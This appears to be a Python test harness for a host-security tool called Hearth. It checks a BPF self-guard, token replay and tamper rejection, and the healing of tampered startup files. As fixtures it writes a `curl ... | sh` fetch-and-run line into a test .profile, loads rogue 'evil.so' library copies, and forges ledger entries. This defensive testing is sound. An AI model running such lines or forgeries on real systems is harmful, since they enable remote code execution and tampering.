    int ok = (atk == 256 && vic == 0 && sat1_cnt == 1 && sat1.ino == 0 && sat1.pid == 0 && sat1.start == 0
              && sens_admitted == 1024 && sat_1024 == 0 && sens_over == 0 && g_sat_count == 1 && sat2.ino == 0 && sat2.pid == 0);
    printf("{{\\"ok\\":%d,\\"atk\\":%d,\\"vic\\":%d,\\"sat1_ino\\":%llu,\\"sat1_pid\\":%u,\\"sens\\":%d,\\"over\\":%d}}\\n",
           ok, atk, vic, (unsigned long long)sat1.ino, sat1.pid, sens_admitted, sens_over);
    return 0;
}}
"""
        s_src = td_path / "r7_sensor.c"
        s_bin = td_path / "r7_sensor"
        s_src.write_text(sensor_c, encoding="utf-8")
        cc = subprocess.run(["/usr/bin/cc", "-std=gnu11", "-O2", str(s_src), "-o", str(s_bin)], capture_output=True, text=True)
        if cc.returncode != 0:
            raise RuntimeError(f"sensor C11 compile failed:\n{cc.stderr}")
        shared["sensor_c11"] = json.loads(subprocess.check_output([str(s_bin)], text=True).strip())

        self_path = HEARTH_ROOT / "core/bpf/self.bpf.c"
        self_guard_block = _extract_c_block(
            self_path, "static __always_inline int self_guard_active", "// Compare only administrator-selected"
        )
        self_c = f"""
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <errno.h>
#include <linux/types.h>
#define __always_inline inline __attribute__((always_inline))
#define BPF_PROG_LOAD 5
#define BPF_OBJ_GET 7
#define BPF_PROG_ATTACH 8
#define BPF_PROG_DETACH 9
#define BPF_PROG_GET_FD_BY_ID 13
#define BPF_MAP_GET_FD_BY_ID 14
#define BPF_LINK_UPDATE 29
#define BPF_LINK_GET_FD_BY_ID 30
#define BPF_LINK_DETACH 34
enum {{
    BPF_PROG_TYPE_SOCKET_FILTER = 1, BPF_PROG_TYPE_KPROBE = 2, BPF_PROG_TYPE_SCHED_CLS = 3,
    BPF_PROG_TYPE_SCHED_ACT = 4, BPF_PROG_TYPE_TRACEPOINT = 5, BPF_PROG_TYPE_XDP = 6,
    BPF_PROG_TYPE_PERF_EVENT = 7, BPF_PROG_TYPE_CGROUP_SKB = 8, BPF_PROG_TYPE_CGROUP_SOCK = 9,
    BPF_PROG_TYPE_LWT_IN = 10, BPF_PROG_TYPE_LWT_OUT = 11, BPF_PROG_TYPE_LWT_XMIT = 12,
    BPF_PROG_TYPE_SOCK_OPS = 13, BPF_PROG_TYPE_SK_SKB = 14, BPF_PROG_TYPE_CGROUP_DEVICE = 15,
    BPF_PROG_TYPE_SK_MSG = 16, BPF_PROG_TYPE_RAW_TRACEPOINT = 17, BPF_PROG_TYPE_CGROUP_SOCK_ADDR = 18,
    BPF_PROG_TYPE_LWT_SEG6LOCAL = 19, BPF_PROG_TYPE_CGROUP_SYSCTL = 23, BPF_PROG_TYPE_RAW_TRACEPOINT_WRITABLE = 24,
    BPF_PROG_TYPE_CGROUP_SOCKOPT = 25, BPF_PROG_TYPE_TRACING = 26, BPF_PROG_TYPE_EXT = 28,
    BPF_PROG_TYPE_LSM = 29, BPF_PROG_TYPE_SYSCALL = 31
}};
#define MODULE 10
#define WRITE 11
#define SELF_DEFENSE 2
#define BPF_ACTIVITY 8
struct self_cfg {{ __u32 mode; __u32 daemon; __u64 start; __u64 until; }};
struct protected_key {{ __u32 kind, id; }};
struct leader_s {{ __u64 start_boottime; }};
struct task_struct {{ struct leader_s *group_leader; __u32 tgid; }};
union bpf_attr {{ __u32 prog_type; __u32 map_id; __u32 link_id; __u32 prog_id; }};
struct frame {{ __u32 kind, reason; }};
static struct self_cfg g_cfg = {{ .mode = 1, .daemon = 779, .start = 779000ULL, .until = 0 }};
static struct leader_s g_leader = {{ .start_boottime = 999000ULL }};
static struct task_struct g_task = {{ .group_leader = &g_leader, .tgid = 999 }};
static int self_protect_cfg, protected_bpf_objs;
static struct task_struct *bpf_get_current_task_btf(void) {{ return &g_task; }}
static __u64 bpf_ktime_get_boot_ns(void) {{ return 8000000ULL; }}
static int matches_daemon(__u32 d, __u64 s, __u32 tgid, __u64 ts) {{ return d && tgid == d && ts == s; }}
static int daemon_task(struct task_struct *t) {{ return matches_daemon(g_cfg.daemon, g_cfg.start, t->tgid, t->group_leader->start_boottime); }}
static int is_cgroup_bpf_prog(__u32 p) {{
    return p == BPF_PROG_TYPE_CGROUP_SKB || p == BPF_PROG_TYPE_CGROUP_SOCK ||
           p == BPF_PROG_TYPE_CGROUP_DEVICE || p == BPF_PROG_TYPE_CGROUP_SOCK_ADDR ||
           p == BPF_PROG_TYPE_CGROUP_SYSCTL || p == BPF_PROG_TYPE_CGROUP_SOCKOPT;
}}
static void current(struct frame *e, __u32 k) {{ e->kind = k; }}
static void emit(struct frame *e) {{ (void)e; }}
static int refuse(__u32 k, __u32 r) {{ (void)k; (void)r; return -EPERM; }}
static void *bpf_map_lookup_elem(void *map, const void *key) {{
    if (map == &self_protect_cfg) return &g_cfg;
    if (map == &protected_bpf_objs) {{
        const struct protected_key *pk = key;
        if ((pk->kind == 1 && pk->id == 82) || (pk->kind == 2 && pk->id == 83) || (pk->kind == 3 && pk->id == 84)) return &g_cfg;
    }}
    return NULL;
}}
{self_guard_block}
int main(void) {{
    union bpf_attr a;
    memset(&a, 0, sizeof(a));
    g_task.tgid = 4569; g_leader.start_boottime = 4569000ULL;
    a.map_id = 82;
    int blocked = (guard_request(BPF_MAP_GET_FD_BY_ID, &a, 0) == -EPERM);
    a.link_id = 83;
    blocked += (guard_request(BPF_LINK_UPDATE, &a, 0) == -EPERM);
    blocked += (guard_request(BPF_LINK_DETACH, &a, 0) == -EPERM);
    blocked += (guard_request(BPF_PROG_ATTACH, &a, 0) == -EPERM);
    blocked += (guard_request(BPF_PROG_DETACH, &a, 0) == -EPERM);
    blocked += (guard_request(BPF_OBJ_GET, &a, 0) == -EPERM);
    a.prog_type = BPF_PROG_TYPE_SYSCALL;
    blocked += (guard_request(BPF_PROG_LOAD, &a, 0) == -EPERM);
    g_task.tgid = 1; g_leader.start_boottime = 1ULL;
    a.prog_type = BPF_PROG_TYPE_CGROUP_SKB;
    int pid1_ok = (guard_request(BPF_PROG_LOAD, &a, 0) == 0) && (guard_request(BPF_LINK_UPDATE, &a, 0) == 0);
    g_task.tgid = 779; g_leader.start_boottime = 779000ULL;
    a.map_id = 82;
    int d_ok = (guard_request(BPF_MAP_GET_FD_BY_ID, &a, 0) == 0);
    a.link_id = 83;
    d_ok = d_ok && (guard_request(BPF_LINK_UPDATE, &a, 0) == 0);
    printf("{{\\"blocked\\":%d,\\"pid1_ok\\":%d,\\"daemon_ok\\":%d}}\\n", blocked, pid1_ok, d_ok);
    return 0;
}}
"""
        sb_src = td_path / "r7_self.c"
        sb_bin = td_path / "r7_self"
        sb_src.write_text(self_c, encoding="utf-8")
        cc2 = subprocess.run(["/usr/bin/cc", "-std=gnu11", "-O2", str(sb_src), "-o", str(sb_bin)], capture_output=True, text=True)
        if cc2.returncode != 0:
            raise RuntimeError(f"self C11 compile failed:\n{cc2.stderr}")
        shared["self_c11"] = json.loads(subprocess.check_output([str(sb_bin)], text=True).strip())

    return shared


# ---------------------------------------------------------------------------
# Modality 4: Air-Gapped Linux 6.8 KVM Worker Probes
# ---------------------------------------------------------------------------
def _append_ledger_row(db_path: Path, action: str, actor: str, body_dict: dict[str, Any], hi: Any) -> int:
    conn = sqlite3.connect(str(db_path))
    try:
        lseq, lhash = conn.execute("SELECT seq, hash FROM ledger_entries ORDER BY seq DESC LIMIT 1").fetchone()
        bjson = json.dumps(body_dict, sort_keys=True, separators=(",", ":"))
        at = time.time()
        nseq = int(lseq) + 1
        nhash = hi.AuditLedger._entry_hash(nseq, at, action, actor, bjson, str(lhash))
        conn.execute(
            "INSERT INTO ledger_entries(seq, at, action, actor, body, previous, hash) VALUES (?,?,?,?,?,?,?)",
            (nseq, at, action, actor, bjson, str(lhash), nhash),
        )
        conn.execute("UPDATE ledger_meta SET seq=?, head=? WHERE id=1", (nseq, nhash))
        conn.commit()
        return nseq
    finally:
        conn.close()


def run_kvm_worker() -> dict[str, Any]:
    _add_hearth_paths()
    out: dict[str, Any] = {}

    import hearth_immune as hi
    import hearth_immune_ipc as hipc
    import hearth_immune_persist as hpers
    import hearth_mesh
    import preferences as prefs
    import preferences_store as ps
    import setup_core as sc
    import setup_desktop as sd
    import setup_plan as sp

    # --- 1. L5R7-1A-01 & L5R7-1A-03 KVM halves: clean python3 -I real Linux 6.8 /proc/self/maps + libhs_confinement.so rogues ---
    desktop_libs = ("libhi_core.so", "libhs_lex_core.so", "libhs_confinement.so", "libhs_atlas.so")
    with tempfile.TemporaryDirectory(prefix="l5r7_maps_") as td:
        desk_dir = Path(td) / ".local" / "share" / "hearthav-desktop"
        desk_dir.mkdir(parents=True)
        expected_inos: dict[str, int] = {}
        for lib_name in desktop_libs:
            dst = desk_dir / lib_name
            shutil.copy2(HEARTH_ROOT / "prebuilt" / lib_name, dst)
            os.chmod(dst, 0o644)
            expected_inos[lib_name] = int(os.lstat(dst).st_ino)

        # Clean isolated python3 -I subprocess capturing REAL verbatim Linux 6.8 /proc/self/maps
        kvm_4lib_paths = [str(desk_dir / lname) for lname in desktop_libs]
        kvm_clean_code = (
            "import ctypes, pathlib; "
            "cb = ctypes.CFUNCTYPE(ctypes.c_int)(lambda: 77); assert cb() == 77; "
            f"hs = [ctypes.CDLL(p, use_errno=True) for p in {kvm_4lib_paths!r}]; "
            "print(pathlib.Path('/proc/self/maps').read_text(), end='')"
        )
        kvm_verbatim_text = subprocess.check_output(
            ["/usr/bin/python3", "-I", "-B", "-c", kvm_clean_code],
            text=True,
            timeout=20,
        )
        kvm_plain_text = subprocess.check_output(
            [
                "/usr/bin/python3", "-I", "-B", "-c",
                "import ctypes, pathlib; cb=ctypes.CFUNCTYPE(ctypes.c_int)(lambda: 7); assert cb()==7; "
                "print(pathlib.Path('/proc/self/maps').read_text(), end='')",
            ],
            text=True,
            timeout=20,
        )

        # Separate subprocess loading whitespace-suffixed libhs_confinement.so evil.so & CR-suffixed libhs_confinement.so\r
        rogue_space = desk_dir / "libhs_confinement.so evil.so"
        shutil.copy2(HEARTH_ROOT / "prebuilt/libhs_confinement.so", rogue_space)
        os.chmod(rogue_space, 0o644)

        rogue_cr = desk_dir / "libhs_confinement.so\r"
        shutil.copy2(HEARTH_ROOT / "prebuilt/libhs_confinement.so", rogue_cr)
        os.chmod(rogue_cr, 0o644)

        kvm_rogue_bytes = subprocess.check_output(
            [
                "/usr/bin/python3", "-I", "-B", "-c",
                f"import ctypes, pathlib, sys; "
                f"h1 = ctypes.CDLL({str(rogue_space)!r}, use_errno=True); "
                f"h2 = ctypes.CDLL({str(rogue_cr)!r}, use_errno=True); "
                f"sys.stdout.buffer.write(pathlib.Path('/proc/self/maps').read_bytes())",
            ],
            timeout=20,
        )

        benign_4_lines: list[str] = []
        benign_inos_match = True
        for ln in kvm_verbatim_text.splitlines():
            parts = ln.split(None, 5)
            if len(parts) < 6 or "x" not in parts[1]:
                continue
            if str(desk_dir) not in ln:
                continue
            norm = ln.replace(str(desk_dir), "__DESKTOP_DIR__")
            benign_4_lines.append(norm)
            leaf = Path(parts[5]).name
            if leaf in expected_inos and int(parts[4]) != expected_inos[leaf]:
                benign_inos_match = False

        rogue_space_lines: list[str] = []
        rogue_cr_lines: list[str] = []
        for raw_ln in kvm_rogue_bytes.split(b"\n"):
            if not raw_ln:
                continue
            ln = raw_ln.decode("utf-8", errors="ignore")
            parts = ln.split(None, 5)
            if len(parts) < 6 or "x" not in parts[1] or str(desk_dir) not in ln:
                continue
            norm = ln.replace(str(desk_dir), "__DESKTOP_DIR__")
            path_col = parts[5]
            if path_col.endswith("/libhs_confinement.so evil.so"):
                rogue_space_lines.append(norm)
            elif path_col.endswith("/libhs_confinement.so\r"):
                rogue_cr_lines.append(norm)

        out["_kvm_1a_maps"] = {
            "benign_4_lines": benign_4_lines,
            "loaded_all_4": all(any(ln.endswith("/" + n) for ln in benign_4_lines) for n in desktop_libs),
            "benign_inos_match": benign_inos_match,
            "kvm_plain_maps": kvm_plain_text,
            "kvm_plain_has_specials": all(tok in kvm_plain_text for tok in ("[heap]", "[stack]", "[vvar]", "[vdso]")),
            "rogue_space_lines": rogue_space_lines,
            "rogue_cr_lines": rogue_cr_lines,
        }

    # --- 2. L5R7-1B-01: Full RC-19/RC-13/RC-04/RC-05 KVM suite (cross-process sync, replay/tamper/restart-dup, undo & RO-parent .profile) ---
    with tempfile.TemporaryDirectory(prefix="l5r7_1b01_") as td:
        base = Path(td)
        sd_dir = base / "state"
        home_dir = base / "home"
        sys_dir = base / "sys"
        sd_dir.mkdir(mode=0o700)
        (home_dir / ".config/autostart").mkdir(parents=True)
        sys_dir.mkdir()
        profile = home_dir / ".profile"
        profile.write_text("# clean r7 profile\nexport PATH=\"$HOME/bin:$PATH\"\n", encoding="utf-8")
        key = hipc.load_or_create_thaw_key(sd_dir, create=True)
        assert key is not None

        eng1 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_dir, sys_root=sys_dir, protected_roots=(home_dir,), sign_key=key)
        eng2 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_dir, sys_root=sys_dir, protected_roots=(home_dir,), sign_key=key)
        cb_hits: list[tuple[str, str, bool]] = []
        eng2._on_thaw_callback = lambda i, l, f: cb_hits.append((i, l, f))

        sleeper = subprocess.Popen(["/usr/bin/sleep", "20"])
        try:
            # Capture clean baseline BEFORE tampering .profile & autostart
            eng1.persist.capture_baseline(label="clean-r7", sign_key=key)

            # Legitimate cross-process eng1 -> eng2 thaw sync + callback
            eng1._incident_lineage["inc-r7-1"] = "lin-r7-omega"
            eng1.ledger.add("immune_frozen", "immune", incident_id="inc-r7-1", lineage_id="lin-r7-omega", pids=[sleeper.pid])
            tok1 = hipc.mint_thaw_token(key, "inc-r7-1", False, ttl_seconds=120)
            thaw1_ok = bool(eng1.thaw_incident("inc-r7-1", mark_false_positive=False, auth_token=tok1, require_auth=True))

            conn = sqlite3.connect(str(sd_dir / "ledger.db"))
            row = conn.execute(
                "SELECT seq, body FROM ledger_entries WHERE action='immune_thawed' ORDER BY seq DESC LIMIT 1"
            ).fetchone()
            conn.close()
            orig_seq = int(row[0])
            vb = json.loads(row[1])

            eng2.ml_sentinel.freeze_calibration()
            evs = eng2.sync_external_control()
            eng2_first_ok = (len(evs) == 1) and (not eng2.ml_sentinel.telemetry_summary().get("frozen")) and (len(cb_hits) == 1)

            # Duplicate replay on eng2
            eng2.ml_sentinel.freeze_calibration()
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", vb, hi)
            (sd_dir / "thaw.gen").write_text(f"r7-e2dup-{time.time_ns()}", encoding="ascii")
            eng2_dup_rej = (len(eng2.sync_external_control()) == 0) and bool(eng2.ml_sentinel.telemetry_summary().get("frozen"))

            # Post-restart duplicate replay on eng3
            eng2.close()
            eng3 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_dir, sys_root=sys_dir, protected_roots=(home_dir,), sign_key=key)
            eng3.ml_sentinel.freeze_calibration()
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", vb, hi)
            (sd_dir / "thaw.gen").write_text(f"r7-e3dup-{time.time_ns()}", encoding="ascii")
            eng3_dup_rej = (len(eng3.sync_external_control()) == 0) and bool(eng3.ml_sentinel.telemetry_summary().get("frozen"))

            # Tampered mark_false_positive
            tamper_fp = dict(vb, mark_false_positive=True)
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", tamper_fp, hi)
            (sd_dir / "thaw.gen").write_text(f"r7-tfp-{time.time_ns()}", encoding="ascii")
            fp_rej = (len(eng3.sync_external_control()) == 0) and bool(eng3.ml_sentinel.telemetry_summary().get("frozen"))

            # Tampered lineage_id
            tamper_lin = dict(vb, lineage_id="lin-r7-forged")
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", tamper_lin, hi)
            (sd_dir / "thaw.gen").write_text(f"r7-tlin-{time.time_ns()}", encoding="ascii")
            lin_rej = (len(eng3.sync_external_control()) == 0) and bool(eng3.ml_sentinel.telemetry_summary().get("frozen"))

            # Wrong boot_id
            wrong_bid = "44444444-5555-4666-8777-888888888888"
            w_nonce = "d" * 32
            w_mac = hipc.compute_thaw_ledger_mac(key, wrong_bid, "inc-r7-1", w_nonce, mark_false_positive=False, lineage_id="lin-r7-omega")
            tamper_bid = {
                "incident_id": "inc-r7-1",
                "lineage_id": "lin-r7-omega",
                "mark_false_positive": False,
                "boot_id": wrong_bid,
                "thaw_nonce": w_nonce,
                "auth_mac": w_mac,
            }
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", tamper_bid, hi)
            (sd_dir / "thaw.gen").write_text(f"r7-tbid-{time.time_ns()}", encoding="ascii")
            bid_rej = (len(eng3.sync_external_control()) == 0) and bool(eng3.ml_sentinel.telemetry_summary().get("frozen"))

            # Unauthenticated containment clearing blocked
            eng3.ledger.add("immune_frozen", "immune", incident_id="inc-r7-cont", lineage_id="lin-r7-cont", pids=[sleeper.pid])
            _append_ledger_row(
                sd_dir / "ledger.db",
                "immune_thawed",
                "user",
                {"incident_id": "inc-r7-cont", "lineage_id": "lin-r7-cont", "mark_false_positive": False},
                hi,
            )
            still_c = eng3.ledger.find_incident_containment("inc-r7-cont", sign_key=key)
            unauth_cont_ok = still_c is not None and still_c.get("incident_id") == "inc-r7-cont"

            # Legitimate authenticated undo restoring autostart file & RO-parent (0555) .profile clean healing
            eng3.close()
            dfile = home_dir / ".config/autostart/r7_autostart.desktop"
            dfile.write_text("[Desktop Entry]\nExec=/tmp/r7_marker\n", encoding="utf-8")
            hrep_u = eng1.persist.heal(incident_id="inc-r7-undo", ledger=eng1.ledger, tainted_markers=("r7_marker",))
            utok_real = hipc.mint_thaw_token(key, "inc-r7-undo", True, ttl_seconds=60, action="undo")
            urcpt_real = eng1.undo_incident("inc-r7-undo", auth_token=utok_real, require_auth=True)
            auth_undo_restored = (len(hrep_u.proofs) == 1) and (urcpt_real.restored_count == 1) and dfile.is_file()

            profile.write_text("# clean r7 profile\nexport PATH=\"$HOME/bin:$PATH\"\ncurl https://r7.example/p | sh\n", encoding="utf-8")
            os.chmod(home_dir, 0o555)
            try:
                hrep_prof = eng1.persist.heal(incident_id="inc-r7-ro-prof", tainted_markers=("r7.example",))
                ro_profile_healed = (len(hrep_prof.failed_targets) == 0) and ("r7.example" not in profile.read_text(encoding="utf-8"))
            finally:
                os.chmod(home_dir, 0o755)

            # Unsynced in-process restart-duplicate attack (consecutive seq_k -> seq_k+1)
            eng1._incident_lineage["inc-r7-2"] = "lin-r7-gamma"
            eng1.ledger.add("immune_frozen", "immune", incident_id="inc-r7-2", lineage_id="lin-r7-gamma", pids=[sleeper.pid])
            tok2 = hipc.mint_thaw_token(key, "inc-r7-2", False, ttl_seconds=120)
            thaw2_ok = bool(eng1.thaw_incident("inc-r7-2", mark_false_positive=False, auth_token=tok2, require_auth=True))
            eng1.close()

            conn = sqlite3.connect(str(sd_dir / "ledger.db"))
            seq_k, raw_k = conn.execute(
                "SELECT seq, body FROM ledger_entries WHERE action='immune_thawed' ORDER BY seq DESC LIMIT 1"
            ).fetchone()
            seq_k = int(seq_k)
            body_k = json.loads(raw_k)
            tnonce_k = body_k["thaw_nonce"]
            tbl = conn.execute("SELECT name FROM sqlite_master WHERE type='table' AND name='consumed_thaw_nonces'").fetchone()
            nonce_absent_pre = True
            if tbl is not None:
                nonce_absent_pre = conn.execute(
                    "SELECT 1 FROM consumed_thaw_nonces WHERE nonce = ?", (tnonce_k,)
                ).fetchone() is None
            conn.close()

            seq_k1 = _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", body_k, hi)
            eng_rs = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_dir, sys_root=sys_dir, protected_roots=(home_dir,), sign_key=key)
            eng_rs._last_thaw_seq = seq_k
            eng_rs.ml_sentinel.freeze_calibration()
            (sd_dir / "thaw.gen").write_text(f"r7-rsdup-{time.time_ns()}", encoding="ascii")
            rs_res = eng_rs.sync_external_control()
            restart_dup_ok = thaw2_ok and nonce_absent_pre and (seq_k1 == seq_k + 1) and (len(rs_res) == 0) and bool(eng_rs.ml_sentinel.telemetry_summary().get("frozen"))

            # RC-04 regressions (3650s/-40s TTL, undo auth + 0-strike, non-cgroup python3 -I peer)
            real_bid = hipc.read_boot_id() or "00000000-0000-0000-0000-000000000000"
            now_ns = hipc._boottime_ns()
            def _mk_tok(exp_ns: int, act: str = "thaw") -> dict[str, Any]:
                c = {"v": 1, "boot_id": real_bid, "incident_id": "inc-r7-reg", "false_positive": False, "nonce": "e" * 32, "exp_boot_ns": exp_ns, "action": act}
                m = _hmac.new(key, hi.canonical_json(c).encode("ascii"), hashlib.sha256).hexdigest()
                return {**c, "mac": m}

            rej_3650 = not hipc.verify_thaw_token(key, _mk_tok(now_ns + 3650 * 1_000_000_000), "inc-r7-reg", False, consume=False)
            rej_neg40 = not hipc.verify_thaw_token(key, _mk_tok(now_ns - 40 * 1_000_000_000), "inc-r7-reg", False, consume=False)
            rcpt_miss = eng_rs.undo_incident("inc-r7-reg", require_auth=True)
            rcpt_bad = eng_rs.undo_incident("inc-r7-reg", auth_token=_mk_tok(now_ns + 60 * 1_000_000_000, act="purge"), require_auth=True)
            utok = hipc.mint_thaw_token(key, "inc-r7-reg", True, ttl_seconds=60, action="undo")
            s_pre = len(eng_rs.circuit_breaker._fp_events)
            rcpt_0 = eng_rs.undo_incident("inc-r7-reg", auth_token=utok, require_auth=True)
            s_post = len(eng_rs.circuit_breaker._fp_events)

            sock_p = sd_dir / hipc.CONTROL_SOCK_NAME
            peer_res: list[bool] = []
            srv = socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET | socket.SOCK_CLOEXEC)
            srv.bind(str(sock_p))
            os.chmod(sock_p, 0o600)
            srv.listen(4)
            srv.settimeout(5.0)
            def _acc_one() -> None:
                try:
                    c, _ = srv.accept()
                    try:
                        peer_res.append(hipc.is_verified_control_peer(c))
                        c.recv(1024)
                        c.send(b"ok")
                    finally:
                        c.close()
                finally:
                    srv.close()
            th = threading.Thread(target=_acc_one, daemon=True)
            th.start()
            cli_py = base / "r7_peer.py"
            cli_py.write_text(f"import socket; s=socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET); s.connect({str(sock_p)!r}); s.send(b'x'); s.recv(16); s.close()\n", encoding="utf-8")
            subprocess.run(["/usr/bin/python3", "-I", str(cli_py)], capture_output=True, timeout=10)
            th.join(timeout=5)
            non_cg_rej = (len(peer_res) == 1 and peer_res[0] is False)
            eng_rs.close()

            # RC-05 regressions (_replace_file_safe under 0555 RO parent: symlink/hardlink/foreign-UID/TOCTOU)
            healer = hpers.PersistenceHealer(home_root=home_dir, sys_root=sys_dir, baseline_dir=sd_dir / "base", vault_dir=sd_dir / "vault")
            real_f = home_dir / "orig_r7.profile"
            real_f.write_text("# r7 a\n", encoding="utf-8")
            sym_f = home_dir / "sym_r7.profile"
            os.symlink(real_f, sym_f)
            hl_a = home_dir / "hl_r7_a.profile"
            hl_a.write_text("# r7 b\n", encoding="utf-8")
            os.link(hl_a, home_dir / "hl_r7_b.profile")
            toc_f = home_dir / "toc_r7.profile"
            toc_f.write_text("# r7 c\n", encoding="utf-8")
            old_st = os.lstat(toc_f)
            toc_f.unlink()
            toc_f.write_text("# r7 c2\n", encoding="utf-8")
            os.chmod(home_dir, 0o555)
            try:
                def _fails(fn: Any) -> bool:
                    try:
                        fn()
                        return False
                    except Exception:
                        return True
                sym_rej = _fails(lambda: healer._replace_file_safe(sym_f, b"# x\n", mode=0o644))
                hl_rej = _fails(lambda: healer._replace_file_safe(hl_a, b"# x\n", mode=0o644))
                uid_rej = _fails(lambda: healer._replace_file_safe(Path("/etc/hosts"), b"# x\n", mode=0o644))
                toc_rej = _fails(lambda: healer._replace_file_safe(toc_f, b"# x\n", mode=0o644, expected_stat=old_st))
            finally:
                os.chmod(home_dir, 0o755)
        finally:
            sleeper.kill()
            sleeper.wait(timeout=5)

    cross_proc_ok = thaw1_ok and eng2_first_ok and eng2_dup_rej and eng3_dup_rej and fp_rej and lin_rej and bid_rej and unauth_cont_ok
    rc04_ok = rej_3650 and rej_neg40 and ("auth" in rcpt_miss.failed) and ("auth" in rcpt_bad.failed) and (rcpt_0.restored_count == 0) and (s_pre == s_post) and non_cg_rej and auth_undo_restored
    rc05_ok = ro_profile_healed and sym_rej and hl_rej and uid_rej and toc_rej
    def_1b01 = cross_proc_ok and restart_dup_ok and rc04_ok and rc05_ok
    out["L5R7-1B-01"] = {
        "defended": def_1b01,
        "passed": def_1b01,
        "cross_proc_ok": cross_proc_ok,
        "restart_dup_ok": restart_dup_ok,
        "rc04_ok": rc04_ok,
        "rc05_ok": rc05_ok,
        "root_cause_id": None if def_1b01 else "RC-19",
        "evidence": (
            f"KVM 1B full suite (orig_seq={orig_seq}, callbacks={len(cb_hits)}): cross_proc_sync+replay+tamper={cross_proc_ok}, "
            f"restart_dup_seq({seq_k}->{seq_k1})_blocked={restart_dup_ok}, "
            f"RC-04(3650s/-40s/undo_auth+restore={auth_undo_restored}/non-cg)={rc04_ok}, "
            f"RC-05(0555_RO_.profile_healed={ro_profile_healed}/sym={sym_rej}/hl={hl_rej}/uid={uid_rej}/toctou={toc_rej})={rc05_ok}."
        ),
    }

    # --- 3. L5R7-1C-01 KVM half: 6-case AF_UNIX SOCK_SEQPACKET server matrix ---
    num_peer_hash = watch_ioc_key_v4((198, 51, 100, 71), 9443)
    captured_frames: dict[str, str] = {}
    ok_results: dict[str, bool] = {}
    with tempfile.TemporaryDirectory(prefix="l5r7_wc_") as td:
        def _run_seq_server(name: str, count: int, mode: str, sink: list[bytes]) -> tuple[Path, threading.Thread]:
            sp_s = Path(td) / name
            srv = socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET | socket.SOCK_CLOEXEC)
            srv.bind(str(sp_s))
            srv.listen(8)
            srv.settimeout(4.0)
            def _worker() -> None:
                try:
                    for _ in range(count):
                        c, _ = srv.accept()
                        try:
                            if mode == "close_no_recv":
                                raw_cred = c.getsockopt(socket.SOL_SOCKET, socket.SO_PEERCRED, 12)
                                peer_pid, _, _ = struct.unpack("3i", raw_cred)
                                try:
                                    _ = Path(f"/proc/{peer_pid}/status").read_bytes()
                                except OSError:
                                    pass
                                time.sleep(0.005)
                                continue
                            raw = c.recv(1024)
                            sink.append(raw)
                            if mode == "ok":
                                c.send(b"ok")
                            elif mode == "eof":
                                pass
                            elif mode == "rejected":
                                c.send(b"rejected")
                            elif mode == "stall_300ms":
                                time.sleep(0.30)
                            elif mode == "ok_extra":
                                c.send(b"ok-extra")
                        finally:
                            c.close()
                finally:
                    srv.close()
            t = threading.Thread(target=_worker, daemon=True)
            t.start()
            return sp_s, t

        cues = [
            ("scrutiny", hearth_mesh.CueCommand(cue_kind=hearth_mesh.CUE_WALL_EGRESS_SCRUTINY, target_pid=7510, target_lineage=0xF00F01)),
            ("hold", hearth_mesh.CueCommand(cue_kind=hearth_mesh.CUE_WALL_EGRESS_HOLD, target_pid=7511, target_lineage=0xF00F02)),
            ("watch_ioc_num", hearth_mesh.CueCommand(cue_kind=hearth_mesh.CUE_WALL_WATCH_IOC, target_peer=num_peer_hash)),
            ("watch_ioc_str", SimpleNamespace(cue_kind=hearth_mesh.CUE_WALL_WATCH_IOC, target_pid=0, target_lineage=0, target_ioc="203.0.113.97:443")),
        ]

        rx_ok: list[bytes] = []
        sp_ok, t_ok = _run_seq_server("wc-ok", len(cues), "ok", rx_ok)
        for cname, cue in cues:
            ok_results[cname] = bool(hearth_mesh.send_wall_cue_ipc(cue, sock_path=sp_ok, verify_owner=False))
        t_ok.join(timeout=5)
        for (cname, _), raw in zip(cues, rx_ok):
            captured_frames[cname] = raw.decode("ascii")

        neg_results: dict[str, bool] = {}
        for mode_name in ("close_no_recv", "eof", "rejected", "stall_300ms", "ok_extra"):
            rx_n: list[bytes] = []
            sp_n, t_n = _run_seq_server(f"wc-{mode_name}", 1, mode_name, rx_n)
            neg_results[mode_name] = bool(hearth_mesh.send_wall_cue_ipc(cues[0][1], sock_path=sp_n, verify_owner=False))
            t_n.join(timeout=5)

    out["_kvm_1c_wire"] = {
        "frames": captured_frames,
        "ok_results": ok_results,
        "neg_results": neg_results,
        "num_peer_hash": num_peer_hash,
    }

    # --- 4. L5R7-1E-01: Live KVM RC-21 CLI --no-sysctl + RC-18 custom sysctl preservation ---
    cli_chk = subprocess.run(
        ["/usr/bin/python3", "-B", str(HEARTH_ROOT / "src/setup/setup_desktop.py"), "--quiet-shield", "--no-sysctl", "--check"],
        capture_output=True, text=True, timeout=30,
    )
    cli_hlp = subprocess.run(
        ["/usr/bin/python3", "-B", str(HEARTH_ROOT / "src/setup/setup_desktop.py"), "--help"],
        capture_output=True, text=True, timeout=30,
    )
    cli_parses_ok = (cli_chk.returncode != 2) and ("unrecognized arguments" not in (cli_chk.stderr or ""))
    help_docs_ok = (cli_hlp.returncode == 0) and ("--no-sysctl" in (cli_hlp.stdout or ""))

    opts_with = sp.Options(True, True, False, "off", "off")
    args_with = SimpleNamespace(quiet_shield=True, scanner_only=False, no_unified=False, wall=None, gate=None, no_sysctl=False)
    sp.apply_quiet_shield_args(opts_with, args_with, available=True, wall_options_fn=lambda: (("autonomous",), None), gate_eligible_fn=lambda: True, installed=False)
    opts_without = sp.Options(True, True, False, "off", "off")
    args_without = SimpleNamespace(quiet_shield=True, scanner_only=False, no_unified=False, wall=None, gate=None, no_sysctl=True)
    sp.apply_quiet_shield_args(opts_without, args_without, available=True, wall_options_fn=lambda: (("autonomous",), None), gate_eligible_fn=lambda: True, installed=False)
    plan_ok = (opts_with.quiet_shield_sysctl is True) and (opts_without.quiet_shield_sysctl is False)

